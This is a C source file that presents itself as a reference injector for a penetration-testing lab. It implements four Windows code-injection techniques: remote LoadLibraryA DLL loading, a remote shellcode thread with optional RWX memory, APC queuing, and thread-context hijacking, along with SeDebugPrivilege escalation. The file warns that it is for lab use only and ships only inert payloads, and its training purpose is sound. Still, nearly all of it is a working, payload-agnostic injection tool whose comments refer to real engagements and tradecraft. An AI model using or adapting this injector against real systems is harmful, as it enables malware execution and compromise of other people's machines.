/*
 * inject.c - reference injector for the PEN-300 Module 04 lab.
 *
 * Implements the four execute strategies against a BENIGN victim you started:
 *   dll    <pid> <dllpath>        remote LoadLibraryA (technique 1)
 *   sc     <pid> <scpath> [rwx]   remote shellcode thread, W^X by default, RWX
 *                                 with the "rwx" arg (technique 2)
 *   apc    <pid> <scpath>         QueueUserAPC to the victim's threads (technique 3,
 *                                 victim must run --alertable)
 *   hijack <pid> <scpath>         SuspendThread/SetThreadContext (technique 4,
 *                                 use a victim started with --threads N)
 *
 * SCOPE / SAFETY: inject ONLY into a victim process you launched yourself, inside
 * your own lab VM. Payloads are inert (MessageBox). Nothing here touches the net.
 *
 * Build (x64 Native Tools Command Prompt for VS 2022):
 *     cl /nologo /Zi inject.c /Fe:inject.exe
 */

#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

#define INJ_RIGHTS (PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | \
                    PROCESS_VM_WRITE | PROCESS_VM_READ | PROCESS_QUERY_INFORMATION)

/* Enable SeDebugPrivilege if we can; needed to open higher-integrity targets.
 * In this lab the victim is yours at the same integrity, so this usually is a
 * no-op, but a real engagement relies on it (and it is itself audited). */
static void enable_debug_priv(void)
{
    HANDLE tok;
    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return;
    LUID luid;
    if (LookupPrivilegeValueA(NULL, SE_DEBUG_NAME, &luid)) {
        TOKEN_PRIVILEGES tp = { .PrivilegeCount = 1 };
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), NULL, NULL);
    }
    CloseHandle(tok);
}

static unsigned char *read_file(const char *path, SIZE_T *outLen)
{
    FILE *f = fopen(path, "rb");
    if (!f) { printf("[!] cannot open %s\n", path); return NULL; }
    fseek(f, 0, SEEK_END); long n = ftell(f); fseek(f, 0, SEEK_SET);
    if (n <= 0) { fclose(f); printf("[!] empty %s\n", path); return NULL; }
    unsigned char *buf = (unsigned char *)malloc(n);
    if (fread(buf, 1, n, f) != (size_t)n) { free(buf); fclose(f); return NULL; }
    fclose(f);
    *outLen = (SIZE_T)n;
    return buf;
}

static HANDLE open_target(DWORD pid)
{
    HANDLE h = OpenProcess(INJ_RIGHTS, FALSE, pid);
    if (!h) printf("[!] OpenProcess(%lu) failed: %lu "
                   "(rights? integrity? bitness?)\n", pid, GetLastError());
    return h;
}

/* Write a payload buffer into the target. If exec==TRUE, flip the page to RX
 * (W^X) unless rwx is requested, and return the remote address; else leave RW. */
static LPVOID remote_write(HANDLE h, const void *data, SIZE_T len,
                           BOOL exec, BOOL rwx)
{
    DWORD initProt = (exec && rwx) ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE;
    LPVOID r = VirtualAllocEx(h, NULL, len, MEM_COMMIT | MEM_RESERVE, initProt);
    if (!r) { printf("[!] VirtualAllocEx: %lu\n", GetLastError()); return NULL; }
    if (!WriteProcessMemory(h, r, data, len, NULL)) {
        printf("[!] WriteProcessMemory: %lu\n", GetLastError());
        VirtualFreeEx(h, r, 0, MEM_RELEASE); return NULL;
    }
    if (exec && !rwx) {
        DWORD old;
        if (!VirtualProtectEx(h, r, len, PAGE_EXECUTE_READ, &old)) {
            printf("[!] VirtualProtectEx: %lu\n", GetLastError());
            VirtualFreeEx(h, r, 0, MEM_RELEASE); return NULL;
        }
    }
    if (exec) FlushInstructionCache(h, r, len);
    printf("[*] payload at %p in pid (%s)\n", r,
           rwx ? "RWX - loud" : (exec ? "RX after W^X" : "RW"));
    return r;
}

static int inject_dll(DWORD pid, const char *dllPath)
{
    char full[MAX_PATH];
    if (!GetFullPathNameA(dllPath, MAX_PATH, full, NULL)) return 1;
    HANDLE h = open_target(pid);
    if (!h) return 1;

    LPVOID rpath = remote_write(h, full, strlen(full) + 1, FALSE, FALSE);
    if (!rpath) { CloseHandle(h); return 1; }

    LPTHREAD_START_ROUTINE pLL =
        (LPTHREAD_START_ROUTINE)GetProcAddress(
            GetModuleHandleA("kernel32.dll"), "LoadLibraryA");

    HANDLE t = CreateRemoteThread(h, NULL, 0, pLL, rpath, 0, NULL);
    if (!t) { printf("[!] CreateRemoteThread: %lu\n", GetLastError());
              CloseHandle(h); return 1; }
    printf("[+] remote LoadLibraryA(\"%s\") running in pid %lu\n", full, pid);
    WaitForSingleObject(t, INFINITE);   /* DllMain has run by now */
    CloseHandle(t); CloseHandle(h);
    return 0;
}

static int inject_shellcode(DWORD pid, const char *scPath, BOOL rwx)
{
    SIZE_T len; unsigned char *sc = read_file(scPath, &len);
    if (!sc) return 1;
    HANDLE h = open_target(pid);
    if (!h) { free(sc); return 1; }

    LPVOID r = remote_write(h, sc, len, TRUE, rwx);
    free(sc);
    if (!r) { CloseHandle(h); return 1; }

    HANDLE t = CreateRemoteThread(h, NULL, 0, (LPTHREAD_START_ROUTINE)r,
                                  NULL, 0, NULL);
    if (!t) { printf("[!] CreateRemoteThread: %lu\n", GetLastError());
              CloseHandle(h); return 1; }
    printf("[+] remote thread on shellcode in pid %lu\n", pid);
    WaitForSingleObject(t, 5000);
    CloseHandle(t); CloseHandle(h);
    return 0;
}

static int inject_apc(DWORD pid, const char *scPath)
{
    SIZE_T len; unsigned char *sc = read_file(scPath, &len);
    if (!sc) return 1;
    HANDLE h = open_target(pid);
    if (!h) { free(sc); return 1; }
    LPVOID r = remote_write(h, sc, len, TRUE, FALSE);
    free(sc);
    if (!r) { CloseHandle(h); return 1; }

    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    THREADENTRY32 te = { .dwSize = sizeof(te) };
    int queued = 0;
    if (Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID != pid) continue;
            HANDLE th = OpenThread(THREAD_SET_CONTEXT, FALSE, te.th32ThreadID);
            if (!th) continue;
            if (QueueUserAPC((PAPCFUNC)r, th, (ULONG_PTR)r)) queued++;
            CloseHandle(th);
        } while (Thread32Next(snap, &te));
    }
    CloseHandle(snap); CloseHandle(h);
    printf("[+] queued APC on %d thread(s) of pid %lu. "
           "It fires when a thread next enters an alertable wait "
           "(run victim.exe --alertable).\n", queued, pid);
    return queued ? 0 : 1;
}

static int inject_hijack(DWORD pid, const char *scPath)
{
    SIZE_T len; unsigned char *sc = read_file(scPath, &len);
    if (!sc) return 1;
    HANDLE h = open_target(pid);
    if (!h) { free(sc); return 1; }
    LPVOID r = remote_write(h, sc, len, TRUE, FALSE);
    free(sc);
    if (!r) { CloseHandle(h); return 1; }

    /* Pick the first thread of the target that we can open for context access. */
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    THREADENTRY32 te = { .dwSize = sizeof(te) };
    HANDLE th = NULL;
    if (Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID != pid) continue;
            th = OpenThread(THREAD_GET_CONTEXT | THREAD_SET_CONTEXT |
                            THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
            if (th) break;
        } while (Thread32Next(snap, &te));
    }
    CloseHandle(snap);
    if (!th) { printf("[!] no openable thread in pid %lu\n", pid);
               CloseHandle(h); return 1; }

    SuspendThread(th);
    CONTEXT ctx = { .ContextFlags = CONTEXT_CONTROL };
    GetThreadContext(th, &ctx);
    /* NOTE: this clobbers a live thread. Correct tradecraft saves ctx and has the
     * payload restore it (or cleanly exits the thread). The benign msgbox stub
     * here ends with a ret / ExitThread so the victim survives; if yours does
     * not, the victim may crash when the thread resumes - that is the lesson. */
    ctx.Rip = (DWORD64)r;
    SetThreadContext(th, &ctx);
    ResumeThread(th);
    printf("[+] hijacked thread in pid %lu; Rip -> %p\n", pid, r);
    CloseHandle(th); CloseHandle(h);
    return 0;
}

int main(int argc, char **argv)
{
    if (argc < 4) {
        printf("usage: %s <dll|sc|apc|hijack> <pid> <path> [rwx]\n", argv[0]);
        return 1;
    }
    enable_debug_priv();
    DWORD pid = (DWORD)strtoul(argv[2], NULL, 10);
    const char *path = argv[3];
    BOOL rwx = (argc >= 5 && strcmp(argv[4], "rwx") == 0);

    if      (strcmp(argv[1], "dll")    == 0) return inject_dll(pid, path);
    else if (strcmp(argv[1], "sc")     == 0) return inject_shellcode(pid, path, rwx);
    else if (strcmp(argv[1], "apc")    == 0) return inject_apc(pid, path);
    else if (strcmp(argv[1], "hijack") == 0) return inject_hijack(pid, path);

    printf("[!] unknown technique %s\n", argv[1]);
    return 1;
}
